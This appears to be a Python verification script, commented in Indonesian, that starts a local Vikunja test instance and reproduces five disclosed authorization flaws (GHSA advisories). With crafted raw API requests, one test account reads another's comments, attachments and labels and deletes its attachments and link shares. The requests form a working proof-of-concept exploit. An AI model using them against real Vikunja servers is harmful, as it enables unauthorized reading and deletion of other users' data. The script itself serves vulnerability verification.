"""Verifikasi independen: reproduksi 5 celah dengan permintaan mentah, cetak status + cuplikan."""
import json, sys, pathlib, secrets, urllib.request
SINI = pathlib.Path(__file__).resolve().parent
sys.path.insert(0, str(SINI)); import vikunja

B = None
def req(metode, path, token=None, isi=None, berkas=None, mentah=False):
    url = B + "/api/v1" + path
    data, kepala = None, {}
    if token: kepala["Authorization"] = "Bearer " + token
    if berkas:
        bnd = "b" + secrets.token_hex(6); nama, kon = berkas
        data = (f'--{bnd}\r\nContent-Disposition: form-data; name="{nama}"; filename="u.txt"\r\n\r\n{kon}\r\n--{bnd}--\r\n').encode()
        kepala["Content-Type"] = "multipart/form-data; boundary=" + bnd
    elif isi is not None:
        data = json.dumps(isi).encode(); kepala["Content-Type"] = "application/json"
    r = urllib.request.Request(url, data, kepala, method=metode)
    try:
        resp = urllib.request.urlopen(r, timeout=15); body = resp.read(); st = resp.status
    except urllib.error.HTTPError as e:
        body = e.read(); st = e.code
    return (st, body) if mentah else (st, json.loads(body))

def akun(n):
    req("POST", "/register", isi={"username": n, "email": n + "@c.test", "password": "sandi-panjang-123"})
    _, t = req("POST", "/login", isi={"username": n, "password": "sandi-panjang-123"})
    return t["token"]

with vikunja.nyala(sys.argv[1]) as basis:
    B = basis
    A, V = akun("aa" + secrets.token_hex(3)), akun("vv" + secrets.token_hex(3))
    # Proyek + tugas tiap orang
    pa = req("PUT", "/projects", A, {"title": "PA"})[1]["id"]
    ta = req("PUT", f"/projects/{pa}/tasks", A, {"title": "TA"})[1]["id"]
    pv = req("PUT", "/projects", V, {"title": "PV"})[1]["id"]
    tv = req("PUT", f"/projects/{pv}/tasks", V, {"title": "TV"})[1]["id"]
    rahasia = "RAHASIA" + secrets.token_hex(6)

    print("### K1 komentar  (GHSA-mr3j)")
    cv = req("PUT", f"/tasks/{tv}/comments", V, {"comment": rahasia})[1]["id"]
    st, b = req("GET", f"/tasks/{ta}/comments/{cv}", A, mentah=True)
    print(f"  A baca komentar V lewat tugas A: {st}  bocor={rahasia.encode() in b}")

    print("### K2/K3 lampiran  (GHSA-jfmm)")
    req("PUT", f"/tasks/{tv}/attachments", V, berkas=("files", rahasia))
    lst = req("GET", f"/tasks/{tv}/attachments", V)[1]
    av = (lst[0]["id"] if isinstance(lst, list) else lst.get("attachments", [{}])[0].get("id"))
    print("  daftar lampiran V bentuk:", type(lst).__name__, (lst if not isinstance(lst, list) else lst[0]).keys() if lst else "-")
    st, b = req("GET", f"/tasks/{ta}/attachments/{av}", A, mentah=True)
    print(f"  A baca lampiran V lewat tugas A: {st}  bocor={rahasia.encode() in b}  cuplik={b[:60]!r}")
    st, b = req("DELETE", f"/tasks/{ta}/attachments/{av}", A, mentah=True)
    st2, _ = req("GET", f"/tasks/{tv}/attachments/{av}", V, mentah=True)
    print(f"  A hapus lampiran V: {st}  lalu V baca sendiri: {st2} (404=terhapus)")

    print("### K4 share  (GHSA-f95f)")
    sv = req("PUT", f"/projects/{pv}/shares", V, {"name": rahasia, "sharing_type": 1})[1]
    print("  buat share V:", sv.get("id"), "| field:", list(sv.keys()))
    daf1 = req("GET", f"/projects/{pv}/shares", V, mentah=True)[1]
    st, b = req("DELETE", f"/projects/{pa}/shares/{sv['id']}", A, mentah=True)
    daf2 = req("GET", f"/projects/{pv}/shares", V, mentah=True)[1]
    print(f"  A hapus share V lewat proyek A: {st}  daftar-V berubah={daf1 != daf2}")

    print("### K5 label  (GHSA-hj5c)")
    lv = req("PUT", "/labels", V, {"title": rahasia})[1]["id"]
    req("PUT", f"/tasks/{tv}/labels", V, {"label_id": lv})
    st, b = req("GET", f"/labels/{lv}", A, mentah=True)
    print(f"  A baca label V: {st}  bocor={rahasia.encode() in b}")
